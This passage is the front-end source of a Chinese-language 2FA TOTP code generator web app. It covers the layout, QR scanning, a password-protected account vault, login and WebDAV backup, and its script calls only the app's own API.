.footer {
  text-align: center;
  padding: 24px 16px;
  margin-top: 24px;
  color: var(--text-muted);
  font-size: 13px;
}
.footer p { margin: 4px 0; }

/* === Responsive === */
@media (max-width: 640px) {
  body { padding: 16px; }
  .header { padding: 12px 16px; }
  .header h1 { font-size: 17px; }
  .content { padding: 20px 16px; }
  .totp-code { font-size: 36px; letter-spacing: 0.15em; }
  .button-group { flex-direction: column; }
  .button-group .btn { flex: none; }
  .tab { padding: 10px 12px; font-size: 13px; }
}
</style>
</head>
<body>
<div class="container">
<div class="header">
<h1><svg class="header-logo" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="16" r="1"/><rect x="3" y="10" width="18" height="12" rx="2"/><path d="M7 10V7a5 5 0 0 1 10 0v3"/></svg>2FA 验证码生成器</h1>
<div class="header-right">
<button class="theme-toggle" onclick="toggleTheme()" title="切换主题"><svg id="themeIcon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="4"/><path d="M12 2v2"/><path d="M12 20v2"/><path d="m4.93 4.93 1.41 1.41"/><path d="m17.66 17.66 1.41 1.41"/><path d="M2 12h2"/><path d="M20 12h2"/><path d="m6.34 17.66-1.41 1.41"/><path d="m19.07 4.93-1.41 1.41"/></svg></button>
<div class="user-info" id="userInfo"><button class="btn btn-primary" onclick="showAuthModal()">登录/注册</button></div>
</div>
</div>
<div class="tabs" id="tabsContainer">
<button class="tab active" data-tab="generator"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="m21 2-2 2m-7.61 7.61a5.5 5.5 0 1 1-7.778 7.778 5.5 5.5 0 0 1 7.777-7.777zm0 0L15.5 7.5m0 0 3 3L22 7l-3-3m-3.5 3.5L19 4"/></svg>生成器</button>
<button class="tab" data-tab="accounts" id="tabAccounts" style="display:none;"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="18" height="11" x="3" y="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>常用账号</button>
<button class="tab" data-tab="history" id="tabHistory" style="display:none;"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="8" height="4" x="8" y="2" rx="1" ry="1"/><path d="M16 4h2a2 2 0 0 1 2 2v14a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2V6a2 2 0 0 1 2-2h2"/></svg>云端记录</button>
</div>
<div class="content">
<div class="tab-content active" id="generator">
<div class="input-group">
<label>密钥 (Secret Key)</label>
<textarea id="secretInput" placeholder="输入 Base32 密钥、十六进制密钥或 otpauth:// URL
支持带空格格式"></textarea>
</div>
<div class="button-group">
<button class="btn btn-primary" onclick="generateCode()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M5 12h14"/><path d="m12 5 7 7-7 7"/></svg>生成验证码</button>
<button class="btn btn-secondary" onclick="startQRScanner()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M14.5 4h-5L7 7H4a2 2 0 0 0-2 2v9a2 2 0 0 0 2 2h16a2 2 0 0 0 2-2V9a2 2 0 0 0-2-2h-3l-2.5-3z"/><circle cx="12" cy="13" r="3"/></svg>扫码</button>
<button class="btn btn-secondary" onclick="uploadQRImage()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" x2="12" y1="3" y2="15"/></svg>上传</button>
<button class="btn btn-secondary" onclick="startScreenshot()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="18" height="18" x="3" y="3" rx="2"/><circle cx="9" cy="9" r="2"/><path d="m21 15-3.086-3.086a2 2 0 0 0-2.828 0L6 21"/></svg>截图</button>
</div>
<div id="resultBox" style="display:none;">
<div class="result-box">
<div>当前验证码</div>
<div class="totp-code" id="totpCode" onclick="smartCopy(document.getElementById('totpCode').textContent)">------</div>
<div class="timer" id="timer">剩余 30 秒</div>
</div>
</div>
<div class="section-title">
<h3><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:16px;height:16px"><path d="M12 8v4l3 3"/><circle cx="12" cy="12" r="10"/></svg>本地历史记录</h3>
<button class="btn btn-secondary btn-sm" onclick="clearLocalHistory()">清空</button>
</div>
<div id="localHistoryList"></div>
</div>
<div class="tab-content" id="accounts">
<div id="vaultLocked">
<div class="vault-notice">
<h3><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:18px;height:18px"><rect width="18" height="11" x="3" y="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>保险库已锁定</h3>
<p id="vaultLockedMessage">请输入保险库密码以解锁常用账号功能。</p>
</div>
<div class="input-group">
<label>保险库密码</label>
<input type="password" id="unlockPassword" placeholder="输入保险库密码">
</div>
<button class="btn btn-primary btn-full" onclick="unlockVault()">解锁</button>
</div>
<div id="vaultUnlocked" style="display:none;">
<div style="display: flex; gap: 10px; margin-bottom: 20px;">
<button class="btn btn-primary" onclick="showAddAccountModal()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:16px;height:16px"><path d="M5 12h14"/><path d="M12 5v14"/></svg>添加账号</button>
<button class="btn btn-success" onclick="showBackupModal()"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:16px;height:16px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" x2="12" y1="15" y2="3"/></svg>备份管理</button>
</div>
<div id="accountsList"></div>
</div>
</div>
<div class="tab-content" id="history">
<div id="guestNotice" class="guest-notice" style="display:none;">您当前是游客模式，请登录以查看个人云端记录</div>
<div id="historyList"></div>
</div>
</div>
</div>

<footer class="footer">
<p>© 2025 2FA Generator. All rights reserved.</p>
<p>由 Daemon 开发</p>
</footer>

<div id="qrScannerModal" class="scanner-modal" style="display: none;">
<div class="scanner-container">
<div class="scanner-header">
<h3><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:20px;height:20px"><path d="M14.5 4h-5L7 7H4a2 2 0 0 0-2 2v9a2 2 0 0 0 2 2h16a2 2 0 0 0 2-2V9a2 2 0 0 0-2-2h-3l-2.5-3z"/><circle cx="12" cy="13" r="3"/></svg>扫描二维码</h3>
<button class="btn btn-secondary" onclick="stopQRScanner()">关闭</button>
</div>
<div class="scanner-preview">
<video id="qrVideo" autoplay playsinline></video>
<canvas id="qrCanvas" style="display: none;"></canvas>
<div class="scanner-overlay">
<div class="scanner-frame"></div>
</div>
</div>
<div class="scanner-status" id="scannerStatus">请将二维码对准扫描框</div>
<div class="scanner-tips">
<p>提示：</p>
<ul>
<li>确保二维码清晰可见</li>
<li>保持适当的距离</li>
<li>光线充足时效果更好</li>
</ul>
</div>
</div>
</div>

<div id="screenshotModal" class="scanner-modal" style="display: none;">
<div class="scanner-container">
<div class="scanner-header">
<h3><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:20px;height:20px"><rect width="18" height="18" x="3" y="3" rx="2"/><circle cx="9" cy="9" r="2"/><path d="m21 15-3.086-3.086a2 2 0 0 0-2.828 0L6 21"/></svg>截图识别二维码</h3>
<button class="btn btn-secondary" onclick="closeScreenshotModal()">关闭</button>
</div>
<div class="scanner-status" id="screenshotStatus">点击下方按钮选择屏幕区域</div>
<button class="btn btn-primary btn-full" onclick="captureScreen()" style="margin-bottom: 15px;">开始截图</button>
<div class="scanner-tips">
<p>使用说明：</p>
<ul>
<li>点击"开始截图"后选择要捕获的窗口或屏幕</li>
<li>确保二维码在截图范围内</li>
<li>系统会自动识别二维码</li>
</ul>
</div>
</div>
</div>

<div class="modal" id="authModal">
<div class="modal-content">
<div class="modal-header">管理员登录</div>
<div class="error-message" id="authError"></div>
<div class="input-group"><label>用户名</label><input type="text" id="authUsername"></div>
<div class="input-group"><label>密码</label><input type="password" id="authPassword"></div>
<div class="modal-footer">
<button class="btn btn-secondary btn-full" onclick="closeAuthModal()">取消</button>
<button class="btn btn-primary btn-full" onclick="login()">登录</button>
</div>
</div>
</div>

<div class="modal" id="adminSettingsModal">
<div class="modal-content">
<div class="modal-header">管理员设置</div>
<div class="error-message" id="adminSettingsError"></div>
<div class="success-message" id="adminSettingsSuccess" style="display:none;background:var(--color-success-bg);color:var(--color-success);padding:12px;border-radius:8px;margin-bottom:16px;"></div>
<div class="backup-section">
<h3><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:16px;height:16px"><rect width="18" height="11" x="3" y="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>修改登录密码</h3>
<div class="input-group"><label>当前密码</label><input type="password" id="currentPassword" placeholder="输入当前密码"></div>
<div class="input-group"><label>新密码</label><input type="password" id="newPassword" placeholder="输入新密码（至少6位）"></div>
<div class="input-group"><label>确认新密码</label><input type="password" id="confirmNewPassword" placeholder="再次输入新密码"></div>
<button class="btn btn-primary" onclick="changePassword()">修改密码</button>
</div>
<div class="modal-footer">
<button class="btn btn-secondary btn-full" onclick="closeAdminSettings()">关闭</button>
</div>
</div>
</div>

<div class="modal" id="vaultSetupModal">
<div class="modal-content">
<div class="modal-header">设置保险库密码</div>
<div class="vault-notice">
<h3>⚠️ 重要提示</h3>
<p>保险库密码用于保护您的 2FA 密钥。请设置强密码（至少 8 位）。</p>
</div>
<div class="error-message" id="vaultSetupError"></div>
<div class="input-group"><label>保险库密码（至少 8 位）</label><input type="password" id="setupVaultPassword"></div>
<div class="input-group"><label>确认密码</label><input type="password" id="confirmVaultPassword"></div>
<div class="modal-footer">
<button class="btn btn-primary btn-full" onclick="setupVaultPassword()">确认设置</button>
</div>
</div>
</div>

<div class="modal" id="editModal">
<div class="modal-content">
<div class="modal-header" id="editModalTitle">添加账号</div>
<div class="error-message" id="editError"></div>
<div class="input-group"><label>账号名称 *</label><input type="text" id="editAccountName" placeholder="例如: Google"></div>
<div class="input-group"><label>密钥 (Secret Key) *</label><textarea id="editAccountSecret" placeholder="支持空格格式"></textarea></div>
<div class="input-group"><label>发行者 (可选)</label><input type="text" id="editAccountIssuer" placeholder="user@example.com"></div>
<div class="modal-footer">
<button class="btn btn-secondary btn-full" onclick="closeEditModal()">取消</button>
<button class="btn btn-primary btn-full" onclick="saveAccount()">保存</button>
</div>
</div>
</div>

<div id="backupModal" class="modal">
<div class="modal-content">
<div class="modal-header">💾 备份恢复管理</div>

<div class="backup-section">
<h3>📥 导出备份</h3>
<div class="backup-buttons">
<button class="btn btn-primary" onclick="exportJSON()">导出 JSON</button>
<button class="btn btn-secondary" onclick="exportTXT()">导出 TXT</button>
</div>
<p style="margin-top: 10px; color: #666; font-size: 13px;">💡 建议定期导出备份文件保存到安全位置</p>
</div>

<div class="backup-section">
<h3>📤 导入备份</h3>
<input type="file" id="importFile" accept=".json,.txt" style="display:none;" onchange="importBackup(event)">
<button class="btn btn-primary" onclick="document.getElementById('importFile').click()">选择文件导入</button>
<p style="margin-top: 10px; color: #666; font-size: 13px;">支持导入 JSON 和 TXT 格式的备份文件</p>
</div>

<div class="backup-section">
<h3>☁️ WebDAV 云备份</h3>
<div class="input-group">
<label>WebDAV 服务器地址</label>
<input type="text" id="webdavUrl" placeholder="https://ogi.teracloud.jp/dav/">
</div>
<div class="input-group">
<label>账户</label>
<input type="text" id="webdavUsername" placeholder="username">
</div>
<div class="input-group">
<label>密码</label>
<input type="password" id="webdavPassword" placeholder="password">
</div>
<div class="input-group">
<label>远程文件夹名称（可选）</label>
<input type="text" id="webdavFolder" placeholder="例如: 2FA_Backup">
</div>
<div id="webdavStatus" class="webdav-status" style="display:none;"></div>
<div class="backup-buttons">
<button class="btn btn-secondary" onclick="testWebDAV()">测试连接</button>
<button class="btn btn-primary" onclick="uploadToWebDAV()">上传到 WebDAV</button>
<button class="btn btn-success" onclick="downloadFromWebDAV()">从 WebDAV 恢复</button>
</div>
<p style="margin-top: 10px; color: #666; font-size: 13px;">💡 支持 TeraCloud、坚果云、Nextcloud 等 WebDAV 服务</p>
</div>

<div class="modal-footer">
<button class="btn btn-secondary btn-full" onclick="closeBackupModal()">关闭</button>
</div>
</div>
</div>

<script>
// === 主题切换功能 ===
function initTheme() {
  const saved = localStorage.getItem('theme');
  if (saved) {
    document.documentElement.setAttribute('data-theme', saved);
  } else if (window.matchMedia('(prefers-color-scheme: dark)').matches) {
    document.documentElement.setAttribute('data-theme', 'dark');
  }
  updateThemeIcon();
}

function toggleTheme() {
  const html = document.documentElement;
  const current = html.getAttribute('data-theme');
  const next = current === 'dark' ? 'light' : 'dark';
  html.setAttribute('data-theme', next);
  localStorage.setItem('theme', next);
  updateThemeIcon();
}

function updateThemeIcon() {
  const isDark = document.documentElement.getAttribute('data-theme') === 'dark';
  const icon = document.getElementById('themeIcon');
  if (icon) {
    // 太阳图标 (亮色模式) 或 月亮图标 (深色模式)
    icon.innerHTML = isDark 
      ? '<path d="M12 3a6 6 0 0 0 9 9 9 9 0 1 1-9-9Z"/>' // 月亮
      : '<circle cx="12" cy="12" r="4"/><path d="M12 2v2"/><path d="M12 20v2"/><path d="m4.93 4.93 1.41 1.41"/><path d="m17.66 17.66 1.41 1.41"/><path d="M2 12h2"/><path d="M20 12h2"/><path d="m6.34 17.66-1.41 1.41"/><path d="m19.07 4.93-1.41 1.41"/>'; // 太阳
  }
}

// 立即初始化主题（避免闪烁）
initTheme();

let sessionToken=sessionStorage.getItem('sessionToken');
let currentUser=null;
let vaultPassword=sessionStorage.getItem('vaultPassword');
let editingAccountId=null;
let savedAccounts=[];
let totpInterval=null;
let accountTotpIntervals={};
let lastGeneratedCode=null;
let currentSecret=null;
let qrStream=null;
let qrScanning=false;
let qrAnimationFrame=null;


document.addEventListener('DOMContentLoaded',async()=>{
  initTabs();
  await checkSession();
  loadLocalHistory();
  loadWebDAVConfig();
  
  if(currentUser && vaultPassword){
    await autoUnlockVault();
  }
});

function initTabs(){
  document.querySelectorAll('.tab').forEach(tab=>{
    tab.addEventListener('click',()=>{
      const targetTab=tab.dataset.tab;
      document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));
      document.querySelectorAll('.tab-content').forEach(c=>c.classList.remove('active'));
      tab.classList.add('active');
      document.getElementById(targetTab).classList.add('active');
      if(targetTab==='generator'&&currentSecret){
        if(!totpInterval){
          totpInterval=setInterval(()=>autoUpdateTOTP(),1000);
        }
      }else if(targetTab!=='generator'){
        if(totpInterval){
          clearInterval(totpInterval);
          totpInterval=null;
        }
      }
      if(targetTab==='accounts'&&currentUser&&vaultPassword)loadSavedAccounts();
      else if(targetTab==='history')loadCloudHistory();
    });
  });
}

async function checkSession(){
  if(!sessionToken)return;
  try{
    const response=await fetch('/api/check-session',{
      headers:{'Authorization':'Bearer ' + sessionToken}
    });
    const data=await response.json();
    if(data.loggedIn){
      currentUser={id:data.userId,username:data.username};
      updateUserInfo();
    }else{
      sessionToken=null;
      sessionStorage.removeItem('sessionToken');
    }
  }catch(error){
    console.error('Check session error:', error);
  }
}

function updateUserInfo(){
  const userInfoEl=document.getElementById('userInfo');
  const tabAccounts=document.getElementById('tabAccounts');
  const tabHistory=document.getElementById('tabHistory');
  
  if(currentUser){
    userInfoEl.innerHTML='<span style="color:var(--color-primary);font-weight:500;">' + currentUser.username + '</span><button class="btn btn-secondary btn-sm" onclick="showAdminSettings()" title="设置"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:14px;height:14px"><path d="M12.22 2h-.44a2 2 0 0 0-2 2v.18a2 2 0 0 1-1 1.73l-.43.25a2 2 0 0 1-2 0l-.15-.08a2 2 0 0 0-2.73.73l-.22.38a2 2 0 0 0 .73 2.73l.15.1a2 2 0 0 1 1 1.72v.51a2 2 0 0 1-1 1.74l-.15.09a2 2 0 0 0-.73 2.73l.22.38a2 2 0 0 0 2.73.73l.15-.08a2 2 0 0 1 2 0l.43.25a2 2 0 0 1 1 1.73V20a2 2 0 0 0 2 2h.44a2 2 0 0 0 2-2v-.18a2 2 0 0 1 1-1.73l.43-.25a2 2 0 0 1 2 0l.15.08a2 2 0 0 0 2.73-.73l.22-.39a2 2 0 0 0-.73-2.73l-.15-.08a2 2 0 0 1-1-1.74v-.5a2 2 0 0 1 1-1.74l.15-.09a2 2 0 0 0 .73-2.73l-.22-.38a2 2 0 0 0-2.73-.73l-.15.08a2 2 0 0 1-2 0l-.43-.25a2 2 0 0 1-1-1.73V4a2 2 0 0 0-2-2z"/><circle cx="12" cy="12" r="3"/></svg></button><button class="btn btn-secondary btn-sm" onclick="logout()">退出</button>';
    // 登录后显示常用账号和云端记录 Tab
    if(tabAccounts) tabAccounts.style.display = 'flex';
    if(tabHistory) tabHistory.style.display = 'flex';
  }else{
    userInfoEl.innerHTML='<button class="btn btn-primary" onclick="showAuthModal()">管理员登录</button>';
    // 游客模式隐藏常用账号和云端记录 Tab
    if(tabAccounts) tabAccounts.style.display = 'none';
    if(tabHistory) tabHistory.style.display = 'none';
  }
  
  const vaultLockedMessage = document.getElementById('vaultLockedMessage');
  if(vaultLockedMessage){
    if(!currentUser){
      vaultLockedMessage.textContent = '当前为游客模式，使用保险库功能请先登录账号。';
    }else{
      vaultLockedMessage.textContent = '请输入保险库密码以解锁常用账号功能。';
    }
  }
}

function showAuthModal(){
  document.getElementById('authModal').classList.add('show');
}

function closeAuthModal(){
  document.getElementById('authModal').classList.remove('show');
}

function showAdminSettings(){
  document.getElementById('adminSettingsModal').classList.add('show');
  document.getElementById('adminSettingsError').classList.remove('show');
  document.getElementById('adminSettingsSuccess').style.display = 'none';
  document.getElementById('currentPassword').value = '';
  document.getElementById('newPassword').value = '';
  document.getElementById('confirmNewPassword').value = '';
}

function closeAdminSettings(){
  document.getElementById('adminSettingsModal').classList.remove('show');
}

async function changePassword(){
  const currentPwd = document.getElementById('currentPassword').value;
  const newPwd = document.getElementById('newPassword').value;
  const confirmPwd = document.getElementById('confirmNewPassword').value;
  const errorEl = document.getElementById('adminSettingsError');
  const successEl = document.getElementById('adminSettingsSuccess');
  
  errorEl.classList.remove('show');
  successEl.style.display = 'none';
  
  if(!currentPwd || !newPwd || !confirmPwd){
    errorEl.textContent = '请填写所有密码字段';
    errorEl.classList.add('show');
    return;
  }
  
  if(newPwd.length < 6){
    errorEl.textContent = '新密码至少需要6位';
    errorEl.classList.add('show');
    return;
  }
  
  if(newPwd !== confirmPwd){
    errorEl.textContent = '两次输入的新密码不一致';
    errorEl.classList.add('show');
    return;
  }
  
  try{
    const response = await fetch('/api/change-password', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': 'Bearer ' + sessionToken
      },
      body: JSON.stringify({ currentPassword: currentPwd, newPassword: newPwd })
    });
    
    const data = await response.json();
    
    if(data.success){
      successEl.textContent = '密码修改成功！';
      successEl.style.display = 'block';
      document.getElementById('currentPassword').value = '';
      document.getElementById('newPassword').value = '';
      document.getElementById('confirmNewPassword').value = '';
    }else{
      errorEl.textContent = data.error || '密码修改失败';
      errorEl.classList.add('show');
    }
  }catch(error){
    errorEl.textContent = '网络错误，请重试';
    errorEl.classList.add('show');
  }
}

async function register(){
  const username=document.getElementById('authUsername').value.trim();
  const password=document.getElementById('authPassword').value;
  const errorEl=document.getElementById('authError');
  errorEl.classList.remove('show');
  if(!username||!password){
    errorEl.textContent='请填写用户名和密码';
    errorEl.classList.add('show');
    return;
  }
  try{
    const response=await fetch('/api/register',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({username:username,password:password})
    });
    const data=await response.json();
    if(data.success){
      showNotification('✅ 注册成功，请登录');
      document.getElementById('authPassword').value='';
    }else{
      errorEl.textContent=data.error;
      errorEl.classList.add('show');
    }
  }catch(error){
    console.error('Register error:', error);
  }
}

async function login(){
  const username=document.getElementById('authUsername').value.trim();
  const password=document.getElementById('authPassword').value;
  const errorEl=document.getElementById('authError');
  errorEl.classList.remove('show');
  if(!username||!password){
    errorEl.textContent='请填写用户名和密码';
    errorEl.classList.add('show');
    return;
  }
  try{
    const response=await fetch('/api/login',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({username:username,password:password})
    });
    const data=await response.json();
    if(data.success){
      sessionToken=data.sessionToken;
      sessionStorage.setItem('sessionToken',sessionToken);
      currentUser={id:data.userId,username:data.username};
      updateUserInfo();
      closeAuthModal();
      showNotification('✅ 登录成功（2小时有效期）');
      
      if(vaultPassword){
        await autoUnlockVault();
      }
    }else{
      errorEl.textContent=data.error;
      errorEl.classList.add('show');
    }
  }catch(error){
    console.error('Login error:', error);
  }
}

function logout(){
  sessionToken=null;
  currentUser=null;
  vaultPassword=null;
  sessionStorage.removeItem('sessionToken');
  sessionStorage.removeItem('vaultPassword');
  showNotification('👋 已退出登录');
  setTimeout(()=>window.location.reload(),1500);
}

async function autoUnlockVault(){
  if(!currentUser || !vaultPassword) return;
  
  try{
    const verifyResponse=await fetch('/api/verify-vault-password',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({vaultPassword:vaultPassword})
    });
    const verifyData=await verifyResponse.json();
    
    if(verifyData.valid){
      document.getElementById('vaultLocked').style.display='none';
      document.getElementById('vaultUnlocked').style.display='block';
      await loadSavedAccounts();
    }else{
      vaultPassword=null;
      sessionStorage.removeItem('vaultPassword');
    }
  }catch(error){
    console.error('Auto unlock error:', error);
  }
}

async function unlockVault(){
  if(!currentUser){
    showNotification('❌ 请先登录以使用保险库功能');
    return;
  }
  
  const password=document.getElementById('unlockPassword').value;
  if(!password){
    showNotification('❌ 请输入密码');
    return;
  }
  
  try{
    const checkResponse=await fetch('/api/check-vault-password',{
      headers:{'Authorization':'Bearer ' + sessionToken}
    });
    const checkData=await checkResponse.json();
    if(!checkData.hasVaultPassword){
      vaultPassword=password;
      sessionStorage.setItem('vaultPassword',vaultPassword);
      showVaultSetupModal();
      return;
    }
    const verifyResponse=await fetch('/api/verify-vault-password',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({vaultPassword:password})
    });
    const verifyData=await verifyResponse.json();
    if(verifyData.valid){
      vaultPassword=password;
      sessionStorage.setItem('vaultPassword',vaultPassword);
      document.getElementById('vaultLocked').style.display='none';
      document.getElementById('vaultUnlocked').style.display='block';
      await loadSavedAccounts();
      showNotification('✅ 保险库已解锁');
    }else{
      showNotification('❌ 密码错误');
    }
  }catch(error){
    console.error('Unlock vault error:', error);
  }
}

function showVaultSetupModal(){
  document.getElementById('setupVaultPassword').value=vaultPassword;
  document.getElementById('vaultSetupModal').classList.add('show');
}

async function setupVaultPassword(){
  const password=document.getElementById('setupVaultPassword').value;
  const confirm=document.getElementById('confirmVaultPassword').value;
  const errorEl=document.getElementById('vaultSetupError');
  errorEl.classList.remove('show');
  if(!password||password.length<8){
    errorEl.textContent='密码至少 8 位';
    errorEl.classList.add('show');
    return;
  }
  if(password!==confirm){
    errorEl.textContent='两次密码不一致';
    errorEl.classList.add('show');
    return;
  }
  try{
    const response=await fetch('/api/setup-vault-password',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({vaultPassword:password})
    });
    const data=await response.json();
    if(data.success){
      vaultPassword=password;
      sessionStorage.setItem('vaultPassword',vaultPassword);
      document.getElementById('vaultSetupModal').classList.remove('show');
      document.getElementById('vaultLocked').style.display='none';
      document.getElementById('vaultUnlocked').style.display='block';
      showNotification('✅ 保险库密码设置成功');
    }else{
      errorEl.textContent=data.error;
      errorEl.classList.add('show');
    }
  }catch(error){
    console.error('Setup vault error:', error);
  }
}

async function loadSavedAccounts(){
  if(!currentUser||!vaultPassword)return;
  try{
    const response=await fetch('/api/saved-accounts',{
      headers:{'Authorization':'Bearer ' + sessionToken}
    });
    const data=await response.json();
    if(data.success){
      savedAccounts=data.accounts;
      renderSavedAccounts();
    }
  }catch(error){
    console.error('Load accounts error:', error);
  }
}

function renderSavedAccounts(){
  const listEl=document.getElementById('accountsList');
  if(savedAccounts.length===0){
    listEl.innerHTML='<div class="empty-state">暂无保存的账号<br><small>可以通过备份管理导入账号</small></div>';
    return;
  }
  listEl.innerHTML=savedAccounts.map(account=>{
    return '<div class="account-card"><div class="account-header"><div><div class="account-name">🏢 ' + escapeHtml(account.account_name) + '</div>' + (account.issuer ? '<div class="account-issuer">' + escapeHtml(account.issuer) + '</div>' : '') + '</div><div class="account-actions"><button class="btn btn-secondary" onclick="editAccount(' + account.id + ')">编辑</button><button class="btn btn-secondary" onclick="deleteAccount(' + account.id + ')">删除</button></div></div><div class="account-code" onclick="smartCopy(document.getElementById(\\'code-' + account.id + '\\').textContent)"><div class="account-code-number" id="code-' + account.id + '">------</div><div class="account-code-timer" id="timer-' + account.id + '">剩余 30 秒</div></div></div>';
  }).join('');
  savedAccounts.forEach(account=>updateAccountTOTP(account.id,account.encrypted_secret));
}

async function updateAccountTOTP(accountId,secret){
  const cleanSecret=secret.replace(/\\s+/g,'').replace(/[-_]/g,'').toUpperCase();
  if(accountTotpIntervals[accountId])clearInterval(accountTotpIntervals[accountId]);
  async function update(){
    try{
      const code=await generateTOTP(cleanSecret);
      const remaining=30-(Math.floor(Date.now()/1000)%30);
      const codeEl=document.getElementById('code-' + accountId);
      const timerEl=document.getElementById('timer-' + accountId);
      if(codeEl)codeEl.textContent=code;
      if(timerEl)timerEl.textContent='剩余 ' + remaining + ' 秒';
    }catch(error){
      console.error('Update TOTP error:', error);
    }
  }
  update();
  accountTotpIntervals[accountId]=setInterval(update,1000);
}

function showAddAccountModal(){
  editingAccountId=null;
  document.getElementById('editModalTitle').textContent='添加账号';
  document.getElementById('editAccountName').value='';
  document.getElementById('editAccountSecret').value='';
  document.getElementById('editAccountIssuer').value='';
  document.getElementById('editModal').classList.add('show');
}

function editAccount(id){
  const account=savedAccounts.find(a=>a.id===id);
  if(!account)return;
  editingAccountId=id;
  document.getElementById('editModalTitle').textContent='编辑账号';
  document.getElementById('editAccountName').value=account.account_name;
  document.getElementById('editAccountSecret').value=account.encrypted_secret;
  document.getElementById('editAccountIssuer').value=account.issuer||'';
  document.getElementById('editModal').classList.add('show');
}

function closeEditModal(){
  document.getElementById('editModal').classList.remove('show');
}

async function saveAccount(){
  const accountName=document.getElementById('editAccountName').value.trim();
  const secret=document.getElementById('editAccountSecret').value.trim();
  const issuer=document.getElementById('editAccountIssuer').value.trim();
  const errorEl=document.getElementById('editError');
  errorEl.classList.remove('show');
  if(!accountName||!secret){
    errorEl.textContent='请填写账号名称和密钥';
    errorEl.classList.add('show');
    return;
  }
  try{
    let parsedSecret=parseInput(secret).replace(/\\s+/g,'').replace(/[-_]/g,'');
    try{
      await generateTOTP(parsedSecret);
    }catch(e){
      errorEl.textContent='密钥格式错误';
      errorEl.classList.add('show');
      return;
    }
    const endpoint=editingAccountId?'/api/update-account':'/api/save-account';
    const body=editingAccountId?{id:editingAccountId,accountName:accountName,secret:parsedSecret,issuer:issuer}:{accountName:accountName,secret:parsedSecret,issuer:issuer};
    const response=await fetch(endpoint,{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify(body)
    });
    const data=await response.json();
    if(data.success){
      closeEditModal();
      await loadSavedAccounts();
      showNotification(editingAccountId?'✅ 账号已更新':'✅ 账号已保存');
    }else{
      errorEl.textContent=data.error;
      errorEl.classList.add('show');
    }
  }catch(error){
    console.error('Save account error:', error);
  }
}

async function deleteAccount(id){
  if(!confirm('确定要删除这个账号吗?'))return;
  try{
    const response=await fetch('/api/delete-account',{
      method:'POST',
      headers:{
        'Content-Type':'application/json',
        'Authorization':'Bearer ' + sessionToken
      },
      body:JSON.stringify({id:id})
    });
    const data=await response.json();
    if(data.success){
      if(accountTotpIntervals[id]){
        clearInterval(accountTotpIntervals[id]);
        delete accountTotpIntervals[id];
      }
      await loadSavedAccounts();
      showNotification('✅ 账号已删除');
    }else{
      showNotification(data.error || '删除失败');
    }
  }catch(error){
    console.error('Delete account error:', error);
  }
}

async function generateCode(){
  const input=document.getElementById('secretInput').value.trim();
  if(!input){
    showNotification('❌ 请输入密钥');
    return;
  }
  try{
    const secret=parseInput(input);
    currentSecret=secret;
    const code=await generateTOTP(secret);
    document.getElementById('totpCode').textContent=code;
    document.getElementById('resultBox').style.display='block';
    
    const copied = await smartCopy(code);
    if(copied){
      showNotification('✅ 验证码已生成并复制: '+code);
    }else{
      showNotification('✅ 验证码已生成: '+code+'（点击可复制）');
    }
    
    saveToLocal(secret);
    if(code!==lastGeneratedCode){
      lastGeneratedCode=code;
      saveToCloud(secret,code);
    }
    if(totpInterval)clearInterval(totpInterval);
